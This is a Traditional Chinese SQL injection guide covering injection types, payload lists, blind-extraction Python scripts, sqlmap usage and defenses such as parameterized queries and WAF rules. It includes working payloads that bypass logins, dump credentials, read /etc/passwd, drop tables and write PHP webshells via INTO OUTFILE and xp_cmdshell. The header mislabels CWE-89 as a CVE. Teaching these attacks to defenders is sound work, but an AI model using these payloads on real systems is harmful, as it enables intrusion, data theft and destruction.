# SQL 注入完整指南

> **OWASP A03:2021 - Injection**  
> **最後更新**: 2026-07-26  
> **風險等級**: 🔴 CRITICAL  
> **CVE**: CWE-89

---

## 📖 目錄

- [核心概念](#核心概念)
- [注入類型分類](#注入類型分類)
- [攻擊場景與 Payload](#攻擊場景與-payload)
- [自動化檢測工具](#自動化檢測工具)
- [防禦措施](#防禦措施)
- [真實案例分析](#真實案例分析)

---

## 核心概念

### 什麼是 SQL 注入？

SQL 注入（SQL Injection）是一種代碼注入技術，攻擊者通過在應用程式的輸入欄位中插入惡意 SQL 語句，欺騙伺服器執行非預期的資料庫操作。

**核心原理**：
```
應用程式將使用者輸入直接拼接到 SQL 查詢中，
而沒有進行適當的驗證或過濾。
```

### 經典範例

**不安全的代碼**：
```python
# ❌ 危險：直接字串拼接
username = request.POST['username']
password = request.POST['password']

query = f"SELECT * FROM users WHERE username='{username}' AND password='{password}'"
cursor.execute(query)
```

**攻擊 Payload**：
```
username: admin' OR '1'='1'--
password: anything

實際執行的 SQL：
SELECT * FROM users WHERE username='admin' OR '1'='1'--' AND password='anything'
                                           ^^^^^^^^^ 永遠為真
結果：繞過身份驗證，登入成功！
```

---

## 注入類型分類

### 1. 基於錯誤的注入 (Error-based SQLi)

**原理**：通過觸發資料庫錯誤，從錯誤訊息中獲取資訊。

**Payload**：
```sql
' AND 1=CONVERT(int, (SELECT @@version))--
' AND extractvalue(1,concat(0x7e,database()))--
' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT((SELECT user()),0x3a,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--
```

**範例輸出**：
```
錯誤：Conversion failed when converting the nvarchar value 'Microsoft SQL Server 2019' to data type int.
```

### 2. 聯合查詢注入 (Union-based SQLi)

**原理**：使用 UNION 語句合併多個 SELECT 結果。

**攻擊流程**：
```sql
-- 步驟 1: 判斷欄位數
' ORDER BY 1--   ✓
' ORDER BY 2--   ✓
' ORDER BY 3--   ✓
' ORDER BY 4--   ✗ (錯誤！說明有 3 個欄位)

-- 步驟 2: 找出顯示位置
' UNION SELECT 1,2,3--

-- 步驟 3: 提取資料庫名稱
' UNION SELECT 1,database(),3--

-- 步驟 4: 提取表名
' UNION SELECT 1,GROUP_CONCAT(table_name),3 FROM information_schema.tables WHERE table_schema=database()--

-- 步驟 5: 提取列名
' UNION SELECT 1,GROUP_CONCAT(column_name),3 FROM information_schema.columns WHERE table_name='users'--

-- 步驟 6: 提取數據
' UNION SELECT 1,GROUP_CONCAT(username,0x3a,password),3 FROM users--
```

### 3. 布林盲注 (Boolean-based Blind SQLi)

**原理**：根據頁面回應的不同判斷 SQL 語句是否成功執行。

**Payload**：
```sql
-- 判斷第一個字元是否為 'a'
' AND SUBSTRING((SELECT database()),1,1)='a'--

-- 判斷資料庫名稱長度
' AND LENGTH(database())=5--

-- 逐字元提取（自動化工具會做）
' AND ASCII(SUBSTRING((SELECT password FROM users WHERE id=1),1,1))>100--
```

**Python 自動化腳本**：
```python
import requests

def boolean_blind_sqli(url, injection_point):
    """布林盲注自動提取"""
    result = ""
    
    for position in range(1, 50):  # 假設最多 50 個字元
        for ascii_val in range(32, 127):  # 可見字元範圍
            payload = f"' AND ASCII(SUBSTRING((SELECT password FROM users WHERE id=1),{position},1))={ascii_val}--"
            
            response = requests.get(f"{url}?{injection_point}={payload}")
            
            if "Login successful" in response.text:  # 根據實際情況調整
                result += chr(ascii_val)
                print(f"[+] Position {position}: {result}")
                break
        
        if ascii_val == 126:  # 沒找到字元，說明已結束
            break
    
    return result
```

### 4. 時間盲注 (Time-based Blind SQLi)

**原理**：通過資料庫延遲函數判斷條件是否成立。

**Payload**：
```sql
-- MySQL
' AND IF(1=1, SLEEP(5), 0)--
' AND (SELECT CASE WHEN (1=1) THEN SLEEP(5) ELSE 0 END)--

-- PostgreSQL
'; SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END--

-- MS SQL
'; IF (1=1) WAITFOR DELAY '00:00:05'--

-- Oracle
' AND DBMS_LOCK.SLEEP(5)--
```

**自動化檢測**：
```python
import time
import requests

def time_based_blind_sqli(url, param):
    """時間盲注檢測"""
    payloads = [
        "' AND SLEEP(5)--",
        "' AND (SELECT CASE WHEN (1=1) THEN SLEEP(5) ELSE 0 END)--",
        "'; WAITFOR DELAY '00:00:05'--"
    ]
    
    for payload in payloads:
        start_time = time.time()
        response = requests.get(f"{url}?{param}={payload}", timeout=10)
        elapsed_time = time.time() - start_time
        
        if elapsed_time >= 5:
            print(f"[VULN] Time-based SQLi detected!")
            print(f"  Payload: {payload}")
            print(f"  Delay: {elapsed_time:.2f}s")
            return True
    
    return False
```

### 5. 堆疊查詢注入 (Stacked Queries SQLi)

**原理**：使用分號執行多條 SQL 語句。

**Payload**：
```sql
-- 創建管理員帳號
'; INSERT INTO users(username, password, role) VALUES('hacker','password','admin')--

-- 刪除表
'; DROP TABLE users--

-- 更新數據
'; UPDATE users SET password='hacked' WHERE username='admin'--

-- 寫入 Webshell (MySQL)
'; SELECT '<?php system($_GET["c"]); ?>' INTO OUTFILE '/var/www/html/shell.php'--
```

---

## 攻擊場景與 Payload

### 場景 1: 登入繞過

```sql
-- 萬用密碼
admin' OR '1'='1'--
admin' OR 1=1--
' OR 'a'='a
') OR ('1'='1

-- 註釋符號變體
admin'--
admin'#
admin'/*

-- 無需密碼
admin' OR '1'='1'-- -
' OR 1=1 LIMIT 1--
```

### 場景 2: 數據提取

```sql
-- 獲取所有使用者
' UNION SELECT NULL,username,password FROM users--

-- 讀取文件 (MySQL)
' UNION SELECT LOAD_FILE('/etc/passwd'),NULL,NULL--

-- 獲取資料庫版本
' UNION SELECT @@version,NULL,NULL--
' UNION SELECT version(),NULL,NULL--  # PostgreSQL
```

### 場景 3: 寫入文件 (Webshell)

```sql
-- MySQL
' UNION SELECT '<?php system($_GET["cmd"]); ?>',NULL,NULL INTO OUTFILE '/var/www/html/shell.php'--

-- MS SQL (需要 xp_cmdshell 啟用)
'; EXEC sp_configure 'show advanced options', 1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE--
'; EXEC xp_cmdshell 'echo ^<?php system($_GET["cmd"]); ?^> > C:\inetpub\wwwroot\shell.php'--
```

### 場景 4: 二次注入 (Second Order SQLi)

**原理**：第一次請求儲存惡意數據，第二次請求觸發注入。

```python
# 步驟 1: 註冊帳號
username = "admin'--"  # 儲存到資料庫

# 步驟 2: 系統使用該 username 構造查詢
query = f"SELECT * FROM users WHERE username='{username}'"
# 實際執行: SELECT * FROM users WHERE username='admin'--'
# 結果: 查詢到 admin 帳號的數據
```

---

## 自動化檢測工具

### 1. SQLMap - 最強大的 SQL 注入工具

```bash
# 基礎掃描
sqlmap -u "http://target.com/page?id=1"

# 指定參數
sqlmap -u "http://target.com/page" --data="id=1&name=test" -p id

# 從 Burp Suite 匯入請求
sqlmap -r request.txt

# 列出資料庫
sqlmap -u "http://target.com/page?id=1" --dbs

# 列出表
sqlmap -u "http://target.com/page?id=1" -D database_name --tables

# 傾印數據
sqlmap -u "http://target.com/page?id=1" -D database_name -T users --dump

# 獲取 Shell
sqlmap -u "http://target.com/page?id=1" --os-shell

# 批量掃描
sqlmap -m urls.txt --batch --random-agent
```

### 2. Ghauri - 進階 SQLi 工具

```bash
# 基礎掃描
ghauri -u "http://target.com/page?id=1"

# Time-based 掃描
ghauri -u "http://target.com/page?id=1" --technique=T

# 批量測試
ghauri -m targets.txt
```

### 3. 手動檢測腳本

```python
#!/usr/bin/env python3
"""SQL 注入快速檢測腳本"""
import requests
import time

class SQLiScanner:
    def __init__(self, url):
        self.url = url
        self.payloads = {
            "error_based": ["'", "\"", "' OR '1'='1", "1' AND '1'='2"],
            "union_based": ["' UNION SELECT NULL--", "' UNION SELECT 1,2,3--"],
            "time_based": ["' AND SLEEP(5)--", "'; WAITFOR DELAY '00:00:05'--"]
        }
    
    def test_error_based(self):
        """測試基於錯誤的注入"""
        print("[*] Testing Error-based SQLi...")
        
        for payload in self.payloads["error_based"]:
            try:
                response = requests.get(f"{self.url}{payload}", timeout=5)
                
                # 檢測 SQL 錯誤關鍵字
                errors = ["SQL syntax", "mysql_fetch", "Warning: mysql", 
                          "ORA-", "Microsoft SQL", "JDBC", "PostgreSQL"]
                
                for error in errors:
                    if error.lower() in response.text.lower():
                        print(f"[VULN] Error-based SQLi detected!")
                        print(f"  Payload: {payload}")
                        print(f"  Error: {error}")
                        return True
            except:
                pass
        
        return False
    
    def test_time_based(self):
        """測試時間盲注"""
        print("[*] Testing Time-based Blind SQLi...")
        
        for payload in self.payloads["time_based"]:
            try:
                start = time.time()
                requests.get(f"{self.url}{payload}", timeout=10)
                elapsed = time.time() - start
                
                if elapsed >= 5:
                    print(f"[VULN] Time-based SQLi detected!")
                    print(f"  Payload: {payload}")
                    print(f"  Delay: {elapsed:.2f}s")
                    return True
            except:
                pass
        
        return False
    
    def scan(self):
        print(f"[*] Scanning: {self.url}")
        
        if self.test_error_based():
            return
        
        if self.test_time_based():
            return
        
        print("[*] No SQLi vulnerabilities detected")

# 使用
scanner = SQLiScanner("http://target.com/page?id=")
scanner.scan()
```

---

## 防禦措施

### 1. 參數化查詢（預編譯）

**Python (pymysql)**：
```python
import pymysql

# ❌ 不安全
username = request.POST['username']
query = f"SELECT * FROM users WHERE username='{username}'"
cursor.execute(query)

# ✅ 安全
username = request.POST['username']
query = "SELECT * FROM users WHERE username=%s"
cursor.execute(query, (username,))
```

**Java (JDBC)**：
```java
// ❌ 不安全
String username = request.getParameter("username");
String query = "SELECT * FROM users WHERE username='" + username + "'";
Statement stmt = conn.createStatement();
ResultSet rs = stmt.executeQuery(query);

// ✅ 安全
String username = request.getParameter("username");
String query = "SELECT * FROM users WHERE username=?";
PreparedStatement pstmt = conn.prepareStatement(query);
pstmt.setString(1, username);
ResultSet rs = pstmt.executeQuery();
```

**PHP (PDO)**：
```php
// ❌ 不安全
$username = $_POST['username'];
$query = "SELECT * FROM users WHERE username='$username'";
$result = mysqli_query($conn, $query);

// ✅ 安全
$username = $_POST['username'];
$query = "SELECT * FROM users WHERE username=:username";
$stmt = $pdo->prepare($query);
$stmt->execute(['username' => $username]);
```

### 2. ORM 框架

```python
# Django ORM - 自動防護 SQLi
from django.contrib.auth.models import User

# ✅ 安全
users = User.objects.filter(username=request.POST['username'])

# ✅ 也安全（參數化）
users = User.objects.raw("SELECT * FROM users WHERE username=%s", [username])

# ❌ 不安全（避免使用 extra() 和原始 SQL）
users = User.objects.extra(where=[f"username='{username}'"])
```

### 3. 輸入驗證

```python
import re

def validate_input(user_input, input_type):
    """輸入驗證"""
    patterns = {
        "numeric": r'^\d+$',
        "alpha": r'^[a-zA-Z]+$',
        "alphanumeric": r'^[a-zA-Z0-9]+$',
        "email": r'^[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}$'
    }
    
    if input_type in patterns:
        if not re.match(patterns[input_type], user_input):
            raise ValueError(f"Invalid {input_type} input")
    
    return user_input

# 使用
try:
    user_id = validate_input(request.GET['id'], 'numeric')
    query = "SELECT * FROM users WHERE id=%s"
    cursor.execute(query, (user_id,))
except ValueError as e:
    return {"error": str(e)}
```

### 4. WAF 規則

**ModSecurity 規則**：
```apache
# 檢測 SQL 關鍵字
SecRule ARGS "@rx (?i)(union|select|insert|update|delete|drop|create)" \
    "id:1001,phase:2,deny,status:403,msg:'SQL Injection Detected'"

# 檢測註釋符號
SecRule ARGS "@rx (--|#|/\*)" \
    "id:1002,phase:2,deny,status:403,msg:'SQL Comment Detected'"
```

---

## 真實案例分析

### 案例 1: Yahoo 聲音漏洞 (2012)

**漏洞**：Yahoo Voices 存在 SQL 注入
**影響**：45 萬筆使用者帳密洩露
**Payload**：`id=' UNION SELECT password FROM users--`

### 案例 2: SonicWall GMS SQLi (CVE-2021-20016)

**CVSS**: 9.8 (Critical)
**Payload**：
```
POST /sgms/reports HTTP/1.1
...
reportId=1' UNION SELECT NULL,user(),database()-- -
```

---

## 📚 參考資源

- [OWASP SQL Injection](https://owasp.org/www-community/attacks/SQL_Injection)
- [SQLMap Documentation](https://github.com/sqlmapproject/sqlmap/wiki)
- [PortSwigger SQL Injection](https://portswigger.net/web-security/sql-injection)

**維護者**: Security Team  
**更新週期**: 每季度
